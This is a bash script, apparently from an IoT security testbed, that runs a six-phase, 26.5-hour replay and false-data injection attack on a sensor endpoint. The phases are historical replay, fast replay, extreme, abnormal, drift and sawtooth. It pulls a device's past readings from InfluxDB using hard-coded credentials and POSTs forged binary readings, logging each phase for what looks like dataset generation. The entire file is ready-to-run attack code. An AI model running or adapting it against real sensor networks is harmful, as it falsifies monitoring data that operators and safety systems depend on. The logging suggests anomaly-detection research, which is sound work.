#!/bin/bash

# ═════════════════════════════════════════════
# CONFIGURATION - VM 156 attacking device 115
# ═════════════════════════════════════════════
TARGET="192.168.1.215"
PORT="5000"
SOURCE_DEVICE="192.168.1.115"
DB_HOST="192.168.1.215"
DB_PORT="8086"
DB_NAME="iot_sensors"
DB_USER="grafana"
DB_PASS="iot_secure_pass"
LOG_FILE="$HOME/iot_attacks/logs/attack_log.csv"

VM_IP=$(hostname -I | awk '{print $1}')

echo "========================================="
echo "26.5-Hour Replay Attack - VM 156 - CORRECT"
echo "========================================="
echo "VM IP: $VM_IP"
echo "Target: $TARGET:$PORT"
echo "Source device: $SOURCE_DEVICE"
echo "Start: $(date)"
echo ""
echo "Attack Schedule:"
echo "  Phase 1: Historical Sequence Replay 12h ago (5h) + 5min break"
echo "  Phase 2: Fast Replay 5x (1h) + 5min break"
echo "  Phase 3: Extreme High/Low ±1.0 (5h) + 5min break"
echo "  Phase 4: Slightly Abnormal (5h) + 5min break"
echo "  Phase 5: Linear Drift (5h) + 5min break"
echo "  Phase 6: Sawtooth Pattern (5h) + 5min break"
echo ""
echo "Total: 26h 30min"
echo "Expected injections: ~10,800"
echo "========================================="

# ═════════════════════════════════════════════
# PHASE 1: Historical Sequence Replay (5 hours)
# ═════════════════════════════════════════════
echo ""
echo "========================================="
echo "[$(date)] PHASE 1: Historical Sequence Replay (5h)"
echo "========================================="
echo "Strategy: Replay entire 5h sequence from 12h ago"
echo "Fetching historical data from 13h-8h ago..."
echo "========================================="

START_TIME=$(date +%s)

# Fetch historical data sequence (5 hour window from 12h ago)
echo "Fetching historical sequence from InfluxDB..."

HISTORICAL_DATA=$(curl -s -G "http://${DB_HOST}:${DB_PORT}/query" \
  --data-urlencode "db=${DB_NAME}" \
  --data-urlencode "q=SELECT temperature, humidity FROM environment WHERE device_ip='${SOURCE_DEVICE}' AND time > now() - 13h AND time < now() - 8h AND temperature > 0 AND humidity > 0 ORDER BY time ASC" \
  -u ${DB_USER}:${DB_PASS})

# Parse with jq - FIXED!
TEMP_ARRAY=($(echo "$HISTORICAL_DATA" | jq -r '.results[0].series[0].values[][1]' 2>/dev/null))
HUM_ARRAY=($(echo "$HISTORICAL_DATA" | jq -r '.results[0].series[0].values[][2]' 2>/dev/null))

ARRAY_SIZE=${#TEMP_ARRAY[@]}

if [ $ARRAY_SIZE -eq 0 ]; then
    echo "  ⚠ No historical data found, using synthetic sequence"
    # Create synthetic 5h sequence (1800 readings)
    TEMP_ARRAY=()
    HUM_ARRAY=()
    for i in {1..1800}; do
        TEMP_ARRAY+=($(awk "BEGIN{print 18 + (rand()*2)}"))
        HUM_ARRAY+=($(awk "BEGIN{print 40 + (rand()*10)}"))
    done
    ARRAY_SIZE=1800
else
    echo "  ✓ Fetched $ARRAY_SIZE historical readings"
    echo "  Temperature range: $(echo "${TEMP_ARRAY[@]}" | tr ' ' '\n' | sort -n | head -1) - $(echo "${TEMP_ARRAY[@]}" | tr ' ' '\n' | sort -n | tail -1)"
    echo "  Humidity range: $(echo "${HUM_ARRAY[@]}" | tr ' ' '\n' | sort -n | head -1) - $(echo "${HUM_ARRAY[@]}" | tr ' ' '\n' | sort -n | tail -1)"
fi

# Replay the sequence for 5 hours
timeout 18000 bash << PHASE1_END
TEMP_ARRAY=(${TEMP_ARRAY[@]})
HUM_ARRAY=(${HUM_ARRAY[@]})
ARRAY_SIZE=$ARRAY_SIZE

count=0
index=0

while true; do
    ((count++))
    
    # Get temperature and humidity from sequence
    OLD_TEMP=\${TEMP_ARRAY[\$index]}
    OLD_HUM=\${HUM_ARRAY[\$index]}
    
    # Convert to hex
    TEMP_INT=\$(awk "BEGIN {printf \"%.0f\", \$OLD_TEMP * 100}")
    HUM_INT=\$(awk "BEGIN {printf \"%.0f\", \$OLD_HUM * 100}")
    
    if [ \$TEMP_INT -lt 0 ]; then
        TEMP_INT=\$(awk "BEGIN {printf \"%.0f\", 65536 + \$TEMP_INT}")
    fi
    
    TEMP_HEX=\$(printf "%04x" \$TEMP_INT 2>/dev/null)
    HUM_HEX=\$(printf "%04x" \$HUM_INT 2>/dev/null)
    
    # Send data
    echo -ne "\x\${TEMP_HEX:0:2}\x\${TEMP_HEX:2:2}\x\${HUM_HEX:0:2}\x\${HUM_HEX:2:2}" | \
    curl -s -X POST \
      -H "Content-Type: application/octet-stream" \
      -H "Content-Length: 4" \
      --data-binary @- \
      http://192.168.1.215:5000/sensor > /dev/null
    
    if [ \$((count % 60)) -eq 0 ]; then
        echo "  [Phase 1] Injection \$count (seq \$index/\$ARRAY_SIZE) - \${OLD_TEMP}°C, \${OLD_HUM}%" | tee -a /tmp/replay_vm156_phase1.log
    fi
    
    # Move to next reading in sequence
    ((index++))
    
    # Loop back to start when sequence ends
    if [ \$index -ge \$ARRAY_SIZE ]; then
        index=0
        echo "  [Phase 1] Sequence replay complete, looping..." | tee -a /tmp/replay_vm156_phase1.log
    fi
    
    sleep 10
done
PHASE1_END

END_TIME=$(date +%s)
DURATION=$((END_TIME - START_TIME))
echo "$(date +"%Y-%m-%d %H:%M:%S"),replay_historical_sequence,${TARGET},5000,${DURATION},completed,vm156" >> "$LOG_FILE"
echo "✓ Phase 1 Complete: $((DURATION / 60)) minutes"

echo "[$(date)] Recovery break (5 min)..."
sleep 300

# ═════════════════════════════════════════════
# PHASE 2: Fast Replay 5x (1 hour)
# ═════════════════════════════════════════════
echo ""
echo "========================================="
echo "[$(date)] PHASE 2: Fast Replay 5x (1h)"
echo "========================================="

# Fetch baseline with jq
RAW_DATA=$(curl -s -G "http://${DB_HOST}:${DB_PORT}/query" \
    --data-urlencode "db=${DB_NAME}" \
    --data-urlencode "q=SELECT temperature, humidity FROM environment WHERE device_ip='${SOURCE_DEVICE}' AND temperature > 0 AND humidity > 0 ORDER BY time DESC LIMIT 1" \
    -u ${DB_USER}:${DB_PASS})

BASELINE_TEMP=$(echo "$RAW_DATA" | jq -r '.results[0].series[0].values[0][1]' 2>/dev/null)
BASELINE_HUM=$(echo "$RAW_DATA" | jq -r '.results[0].series[0].values[0][2]' 2>/dev/null)

if [ -z "$BASELINE_TEMP" ] || [ "$BASELINE_TEMP" == "null" ]; then
    BASELINE_TEMP="20.0"
    BASELINE_HUM="45.0"
fi

echo "  ✓ Baseline: ${BASELINE_TEMP}°C, ${BASELINE_HUM}%"

TEMP_INT=$(awk "BEGIN {printf \"%.0f\", $BASELINE_TEMP * 100}")
HUM_INT=$(awk "BEGIN {printf \"%.0f\", $BASELINE_HUM * 100}")
BASELINE_TEMP_HEX=$(printf "%04x" $TEMP_INT)
BASELINE_HUM_HEX=$(printf "%04x" $HUM_INT)

START_TIME=$(date +%s)

timeout 3600 bash << PHASE2_END
count=0
while true; do
    ((count++))
    
    echo -ne "\x${BASELINE_TEMP_HEX:0:2}\x${BASELINE_TEMP_HEX:2:2}\x${BASELINE_HUM_HEX:0:2}\x${BASELINE_HUM_HEX:2:2}" | \
    curl -s -X POST \
      -H "Content-Type: application/octet-stream" \
      -H "Content-Length: 4" \
      --data-binary @- \
      http://192.168.1.215:5000/sensor > /dev/null
    
    if [ \$((count % 100)) -eq 0 ]; then
        echo "  [Phase 2] Fast injection \$count" | tee -a /tmp/replay_vm156_phase2.log
    fi
    
    sleep 2
done
PHASE2_END

END_TIME=$(date +%s)
DURATION=$((END_TIME - START_TIME))
echo "$(date +"%Y-%m-%d %H:%M:%S"),replay_fast_5x,${TARGET},5000,${DURATION},completed,vm156" >> "$LOG_FILE"
echo "✓ Phase 2 Complete: $((DURATION / 60)) minutes"

echo "[$(date)] Recovery break (5 min)..."
sleep 300

# ═════════════════════════════════════════════
# PHASE 3: Extreme High/Low ±1.0 (5 hours)
# ═════════════════════════════════════════════
echo ""
echo "========================================="
echo "[$(date)] PHASE 3: Extreme High/Low ±1.0 (5h)"
echo "========================================="

START_TIME=$(date +%s)

timeout 18000 bash << 'PHASE3_END'
count=0
while true; do
    ((count++))
    
    if [ $((count % 2)) -eq 0 ]; then
        EXTREME_TEMP=$(awk 'BEGIN{srand(); print 100.0 + (rand()*2)-1}')
        EXTREME_HUM=$(awk 'BEGIN{srand(); print 100.0 + (rand()*2)-1}')
    else
        EXTREME_TEMP=$(awk 'BEGIN{srand(); print -40.0 + (rand()*2)-1}')
        EXTREME_HUM=$(awk 'BEGIN{srand(); print 0.0 + (rand()*2)}')
    fi
    
    TEMP_INT=$(awk "BEGIN {printf \"%.0f\", $EXTREME_TEMP * 100}")
    HUM_INT=$(awk "BEGIN {printf \"%.0f\", $EXTREME_HUM * 100}")
    
    if [ $TEMP_INT -lt 0 ]; then
        TEMP_INT=$(awk "BEGIN {printf \"%.0f\", 65536 + $TEMP_INT}")
    fi
    
    TEMP_HEX=$(printf "%04x" $TEMP_INT 2>/dev/null)
    HUM_HEX=$(printf "%04x" $HUM_INT 2>/dev/null)
    
    echo -ne "\x${TEMP_HEX:0:2}\x${TEMP_HEX:2:2}\x${HUM_HEX:0:2}\x${HUM_HEX:2:2}" | \
    curl -s -X POST \
      -H "Content-Type: application/octet-stream" \
      -H "Content-Length: 4" \
      --data-binary @- \
      http://192.168.1.215:5000/sensor > /dev/null
    
    if [ $((count % 60)) -eq 0 ]; then
        echo "  [Phase 3] Injection $count - ${EXTREME_TEMP}°C, ${EXTREME_HUM}%" | tee -a /tmp/replay_vm156_phase3.log
    fi
    
    sleep 10
done
PHASE3_END

END_TIME=$(date +%s)
DURATION=$((END_TIME - START_TIME))
echo "$(date +"%Y-%m-%d %H:%M:%S"),replay_extreme,${TARGET},5000,${DURATION},completed,vm156" >> "$LOG_FILE"
echo "✓ Phase 3 Complete: $((DURATION / 60)) minutes"

echo "[$(date)] Recovery break (5 min)..."
sleep 300

# ═════════════════════════════════════════════
# PHASE 4: Slightly Abnormal (5 hours)
# ═════════════════════════════════════════════
echo ""
echo "========================================="
echo "[$(date)] PHASE 4: Slightly Abnormal (5h)"
echo "========================================="

START_TIME=$(date +%s)

timeout 18000 bash << PHASE4_END
count=0
while true; do
    ((count++))
    
    ABNORMAL_TEMP=\$(awk -v min=-10 -v max=30 'BEGIN{srand(); print min+rand()*(max-min)}')
    HUM_OFFSET=\$(awk 'BEGIN{srand(); print (rand()*20)-10}')
    ABNORMAL_HUM=\$(awk -v base=$BASELINE_HUM -v offset=\$HUM_OFFSET 'BEGIN{print base+offset}')
    ABNORMAL_HUM=\$(awk -v h=\$ABNORMAL_HUM 'BEGIN{if(h<0) print 0; else if(h>100) print 100; else print h}')
    
    TEMP_INT=\$(awk "BEGIN {printf \"%.0f\", \$ABNORMAL_TEMP * 100}")
    HUM_INT=\$(awk "BEGIN {printf \"%.0f\", \$ABNORMAL_HUM * 100}")
    
    if [ \$TEMP_INT -lt 0 ]; then
        TEMP_INT=\$(awk "BEGIN {printf \"%.0f\", 65536 + \$TEMP_INT}")
    fi
    
    TEMP_HEX=\$(printf "%04x" \$TEMP_INT 2>/dev/null)
    HUM_HEX=\$(printf "%04x" \$HUM_INT 2>/dev/null)
    
    echo -ne "\x\${TEMP_HEX:0:2}\x\${TEMP_HEX:2:2}\x\${HUM_HEX:0:2}\x\${HUM_HEX:2:2}" | \
    curl -s -X POST \
      -H "Content-Type: application/octet-stream" \
      -H "Content-Length: 4" \
      --data-binary @- \
      http://192.168.1.215:5000/sensor > /dev/null
    
    if [ \$((count % 60)) -eq 0 ]; then
        echo "  [Phase 4] Injection \$count - \${ABNORMAL_TEMP}°C, \${ABNORMAL_HUM}%" | tee -a /tmp/replay_vm156_phase4.log
    fi
    
    sleep 10
done
PHASE4_END

END_TIME=$(date +%s)
DURATION=$((END_TIME - START_TIME))
echo "$(date +"%Y-%m-%d %H:%M:%S"),replay_abnormal,${TARGET},5000,${DURATION},completed,vm156" >> "$LOG_FILE"
echo "✓ Phase 4 Complete: $((DURATION / 60)) minutes"

echo "[$(date)] Recovery break (5 min)..."
sleep 300

# ═════════════════════════════════════════════
# PHASE 5: Linear Drift (5 hours)
# ═════════════════════════════════════════════
echo ""
echo "========================================="
echo "[$(date)] PHASE 5: Linear Drift (5h)"
echo "========================================="

START_TIME=$(date +%s)

timeout 18000 bash << PHASE5_END
count=0
DRIFT_TEMP=$BASELINE_TEMP

while true; do
    ((count++))
    
    if [ \$((count % 30)) -eq 0 ]; then
        DRIFT_TEMP=\$(awk -v t=\$DRIFT_TEMP 'BEGIN{print t+0.5}')
    fi
    
    TEMP_INT=\$(awk "BEGIN {printf \"%.0f\", \$DRIFT_TEMP * 100}")
    HUM_INT=\$(awk "BEGIN {printf \"%.0f\", $BASELINE_HUM * 100}")
    
    TEMP_HEX=\$(printf "%04x" \$TEMP_INT 2>/dev/null)
    HUM_HEX=\$(printf "%04x" \$HUM_INT 2>/dev/null)
    
    echo -ne "\x\${TEMP_HEX:0:2}\x\${TEMP_HEX:2:2}\x\${HUM_HEX:0:2}\x\${HUM_HEX:2:2}" | \
    curl -s -X POST \
      -H "Content-Type: application/octet-stream" \
      -H "Content-Length: 4" \
      --data-binary @- \
      http://192.168.1.215:5000/sensor > /dev/null
    
    if [ \$((count % 60)) -eq 0 ]; then
        echo "  [Phase 5] Injection \$count - \${DRIFT_TEMP}°C" | tee -a /tmp/replay_vm156_phase5.log
    fi
    
    sleep 10
done
PHASE5_END

END_TIME=$(date +%s)
DURATION=$((END_TIME - START_TIME))
echo "$(date +"%Y-%m-%d %H:%M:%S"),replay_linear_drift,${TARGET},5000,${DURATION},completed,vm156" >> "$LOG_FILE"
echo "✓ Phase 5 Complete: $((DURATION / 60)) minutes"

echo "[$(date)] Recovery break (5 min)..."
sleep 300

# ═════════════════════════════════════════════
# PHASE 6: Sawtooth Pattern (5 hours)
# ═════════════════════════════════════════════
echo ""
echo "========================================="
echo "[$(date)] PHASE 6: Sawtooth Pattern (5h)"
echo "========================================="

START_TIME=$(date +%s)

timeout 18000 bash << PHASE6_END
count=0
cycle_position=0

while true; do
    ((count++))
    ((cycle_position++))
    
    if [ \$cycle_position -le 10 ]; then
        SAWTOOTH_TEMP=\$(awk -v pos=\$cycle_position 'BEGIN{print 15 + (pos * 2)}')
    else
        fall_pos=\$((cycle_position - 10))
        SAWTOOTH_TEMP=\$(awk -v pos=\$fall_pos 'BEGIN{print 35 - pos}')
    fi
    
    if [ \$cycle_position -ge 30 ]; then
        cycle_position=0
    fi
    
    TEMP_INT=\$(awk "BEGIN {printf \"%.0f\", \$SAWTOOTH_TEMP * 100}")
    HUM_INT=\$(awk "BEGIN {printf \"%.0f\", $BASELINE_HUM * 100}")
    
    TEMP_HEX=\$(printf "%04x" \$TEMP_INT 2>/dev/null)
    HUM_HEX=\$(printf "%04x" \$HUM_INT 2>/dev/null)
    
    echo -ne "\x\${TEMP_HEX:0:2}\x\${TEMP_HEX:2:2}\x\${HUM_HEX:0:2}\x\${HUM_HEX:2:2}" | \
    curl -s -X POST \
      -H "Content-Type: application/octet-stream" \
      -H "Content-Length: 4" \
      --data-binary @- \
      http://192.168.1.215:5000/sensor > /dev/null
    
    if [ \$((count % 60)) -eq 0 ]; then
        echo "  [Phase 6] Injection \$count - \${SAWTOOTH_TEMP}°C" | tee -a /tmp/replay_vm156_phase6.log
    fi
    
    sleep 10
done
PHASE6_END

END_TIME=$(date +%s)
DURATION=$((END_TIME - START_TIME))
echo "$(date +"%Y-%m-%d %H:%M:%S"),replay_sawtooth,${TARGET},5000,${DURATION},completed,vm156" >> "$LOG_FILE"
echo "✓ Phase 6 Complete: $((DURATION / 60)) minutes"

echo ""
echo "========================================="
echo "26.5-HOUR REPLAY ATTACK COMPLETE! (VM 156)"
echo "========================================="
echo "End: $(date)"
echo "Total injections: ~10,800"
echo "========================================="
